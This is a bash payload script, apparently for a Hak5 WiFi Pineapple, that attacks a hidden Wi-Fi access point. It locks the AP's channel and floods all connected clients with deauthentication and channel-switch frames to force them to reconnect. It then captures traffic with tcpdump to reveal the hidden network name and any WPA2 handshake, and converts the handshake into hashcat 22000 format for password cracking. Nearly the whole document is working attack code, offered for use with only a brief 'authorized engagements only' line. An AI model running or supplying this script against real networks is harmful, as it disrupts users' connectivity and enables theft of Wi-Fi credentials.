#!/bin/bash
# Title: Hidden Network Reauth
# Author: DaGromflomite
# Description: For a HIDDEN access point selected in Recon: lock its channel, flood-reauth all clients (deauth / channel-switch / combined) to force a reconnect, capture the association/probe frames that decloak the hidden SSID AND any WPA2 handshake, convert to a hashcat 22000, and report plainly what it got - the decloaked network name and whether a handshake was collected (crackable, partial, or none).
# Version: 1.1
#
# Modeled on Hak5's own /root/payloads/recon/access_point/channel-capture payload:
#  - target comes from the Recon selection via _RECON_SELECTED_AP_* env vars
#  - FULL-frame capture uses raw tcpdump on wlan1mon (NOT WIFI_PCAP_START, which is
#    an optimized/filtered capture that can drop the association frame carrying the SSID)
#  - channel locked with PINEAPPLE_EXAMINE_BSSID, released with PINEAPPLE_EXAMINE_RESET
# Authorized engagements only.

# ---- target from the Recon selection ----
bssid="${_RECON_SELECTED_AP_BSSID:-${_RECON_SELECTED_AP_MAC_ADDRESS:-}}"
channel="${_RECON_SELECTED_AP_CHANNEL:-}"
ssid="${_RECON_SELECTED_AP_SSID:-${_RECON_SELECTED_AP_BEACONED_SSID:-Hidden AP}}"
hidden="${_RECON_SELECTED_AP_HIDDEN:-}"
clients="${_RECON_SELECTED_AP_CLIENT_COUNT:-0}"
enc="${_RECON_SELECTED_AP_ENCRYPTION_TYPE:-unknown}"
ssid="${ssid//$'\n'/ }"; ssid="${ssid//$'\r'/ }"; ssid="${ssid//$'\t'/ }"

capture_active=0
channel_locked=0
tcpdump_pid=""
pcap_file=""

fail() { LOG "$1"; ERROR_DIALOG "$1"; exit 1; }

cleanup() {
    if (( capture_active )); then
        if [[ -n "$tcpdump_pid" ]] && kill -0 "$tcpdump_pid" 2>/dev/null; then
            kill -INT "$tcpdump_pid" 2>/dev/null
            wait "$tcpdump_pid" 2>/dev/null
        fi
        capture_active=0
    fi
    if (( channel_locked )); then
        PINEAPPLE_EXAMINE_RESET && channel_locked=0 || LOG "Failed to resume channel hopping"
    fi
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

# ---- must be launched on an AP from Recon ----
if [[ ! "$bssid" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || [[ ! "$channel" =~ ^[0-9]+$ ]]; then
    fail "Select an access point in Recon first (BSSID and channel required)."
fi

# ---- HIDDEN-only gate (value format handled defensively: 1/true/yes/hidden) ----
hl=$(printf '%s' "$hidden" | tr 'A-Z' 'a-z')
case "$hl" in
    1|true|yes|hidden|decloaked) : ;;
    *) PROMPT "This payload is for HIDDEN networks only.
'$ssid' ($bssid) is not flagged hidden - exiting."; exit 0 ;;
esac

# ---- WPA3 is out of capability (deauth rejected by PMF) ----
if printf '%s' "$enc" | grep -qi "wpa3\|sae"; then
    conf=$(CONFIRMATION_DIALOG "Encryption looks like WPA3 ($enc).
Deauth + handshake capture almost always FAILS on WPA3/PMF.
Continue anyway?") || exit 0
    [[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0
fi

# ---- warn if no clients (nothing to reauth = no handshake) ----
if [[ "$clients" =~ ^[0-9]+$ ]] && (( clients == 0 )); then
    conf=$(CONFIRMATION_DIALOG "$ssid shows 0 connected clients.
With no client there is no handshake to force. Continue anyway?") || exit 0
    [[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0
fi

# ---- pick the reauth type ----
csa="Channel-Switch (CSA)"
all="Deauth all clients"
both="Combined (deauth + CSA)"
mode=$(LIST_PICKER "Reauth $ssid ($clients clients)" "$both" "$all" "$csa" "$both") || exit 0

conf=$(CONFIRMATION_DIALOG "Reauth ALL clients on
$ssid ($bssid) ch $channel
mode: $mode ?") || exit 0
[[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0

# ---- need the monitor interface for a full-frame capture ----
[[ -d /sys/class/net/wlan1mon ]] || fail "wlan1mon unavailable. Start Wi-Fi Recon first."
command -v tcpdump >/dev/null 2>&1 || fail "tcpdump is required."
command -v hcxpcapngtool >/dev/null 2>&1 || fail "hcxpcapngtool is required."

# ---- lock the AP's channel (verified pattern from channel-capture) ----
DURATION=35
channel_locked=1
PINEAPPLE_EXAMINE_BSSID "$bssid" "$((DURATION + 10))" || fail "Could not lock the AP channel."

# ---- start FULL capture on the locked channel ----
mkdir -p /root/loot/pcap || fail "Cannot create pcap loot directory."
pcap_file="/root/loot/pcap/hidden_reauth-$(date +%Y%m%d-%H%M%S)-$$.pcap"
( set -o noclobber; : > "$pcap_file" ) || fail "Cannot reserve pcap file."
tcpdump -i wlan1mon -s 0 -U -w "$pcap_file" >/dev/null 2>&1 &
tcpdump_pid=$!
capture_active=1
sleep 1
kill -0 "$tcpdump_pid" 2>/dev/null || fail "Capture failed to start (tcpdump)."
LOG "Capturing full frames on ch $channel -> $pcap_file"

# ---- reauth flood: 3 bursts across the capture window ----
send_reauth() {
    case "$mode" in
        "$csa")  PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
        "$all")  PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel" ;;
        "$both") PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel"
                 PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
    esac
}
for b in 1 2 3; do
    send_reauth; LOG "reauth burst $b/3"; sleep 10
done
sleep 5

# ---- stop capture + unlock ----
cleanup

# ---- convert to hashcat 22000 ----
mkdir -p /root/loot/handshakes
out="/root/loot/handshakes/hidden_reauth-$(date +%Y%m%d-%H%M%S).hc22000"
hcxpcapngtool -o "$out" "$pcap_file" >/dev/null 2>&1

# ---- decloak: pull the hidden SSID the capture revealed for THIS target ----
# A hidden AP hides its name in beacons, but it leaks in probe responses and in
# the association requests clients send when they (re)connect. Pull the most
# common non-empty SSID tied to the target BSSID.
lb=$(printf '%s' "$bssid" | tr 'A-Z' 'a-z')
found_name=$(tcpdump -nn -e -r "$pcap_file" \
    "wlan host $bssid and (wlan subtype probe-resp or wlan subtype assoc-req or wlan subtype reassoc-req or wlan subtype beacon)" \
    2>/dev/null \
    | sed -n "s/.*BSSID:$lb[^(]*(\([^)]*\)).*/\1/p" \
    | sed '/^$/d' | sort | uniq -c | sort -rn \
    | awk 'NR==1{$1="";sub(/^[ \t]*/,"");print; exit}')
case "$found_name" in ""|Broadcast|wildcard) found_name="" ;; esac

# ---- did any EAPOL (handshake) frames for the target show up at all? ----
eapol=$(tcpdump -nn -r "$pcap_file" "wlan host $bssid and ether proto 0x888e" 2>/dev/null | grep -c .)
eapol=${eapol:-0}

# ---- crackable handshake lines (hashcat 22000) for the target ----
tb=$(printf '%s' "$bssid" | tr 'A-Z' 'a-z' | tr -d ':')
total=$(grep -ac '^WPA' "$out" 2>/dev/null); total=${total:-0}
tgt=$(grep -a '^WPA' "$out" 2>/dev/null | awk -F'*' -v b="$tb" 'tolower($4)==b{c++} END{print c+0}')

# ---- report plainly: the decloaked name, then the handshake outcome ----
if [ "$tgt" -gt 0 ]; then
    extra=""; [ $((total - tgt)) -gt 0 ] && extra=$(printf '\n(+%s co-channel line(s) also saved)' "$((total - tgt))")
    LOG "Hidden network name discovered: ${found_name:-$ssid} | handshake CRACKABLE ($tgt)"
    ALERT "Hidden network name discovered: ${found_name:-$ssid}
Handshake collected: CRACKABLE ($tgt line(s)).
22000: $out
pcap:  $pcap_file$extra"
elif [ "$eapol" -gt 0 ]; then
    [ "$total" -eq 0 ] && rm -f "$out" 2>/dev/null
    LOG "Hidden network name discovered: ${found_name:-$ssid} | handshake PARTIAL"
    ALERT "Hidden network name discovered: ${found_name:-$ssid}
Handshake collected: PARTIAL (EAPOL frames seen, not a full crackable pair yet).
Re-run while the client is active to complete it.
Raw pcap kept: $pcap_file"
elif [ "$total" -gt 0 ]; then
    LOG "Hidden network name discovered: ${found_name:-$ssid} | handshakes co-channel only"
    ALERT "Hidden network name discovered: ${found_name:-$ssid}
$total handshake line(s) captured on ch $channel, but NONE for this target yet.
Saved: $out
Raw pcap: $pcap_file"
elif [ -n "$found_name" ]; then
    rm -f "$out" 2>/dev/null
    LOG "Hidden network AP name found: $found_name | no handshake"
    ALERT "Hidden network AP name found: $found_name
No handshake collected.
Tip: make sure a client is connected to the AP, then run again.
Raw pcap kept: $pcap_file"
else
    rm -f "$out" 2>/dev/null
    LOG "No decloak, no handshake"
    ALERT "Hidden SSID not decloaked and no handshake captured.
Make sure a client is connected to the AP, then retry.
Raw pcap kept: $pcap_file"
fi
exit 0
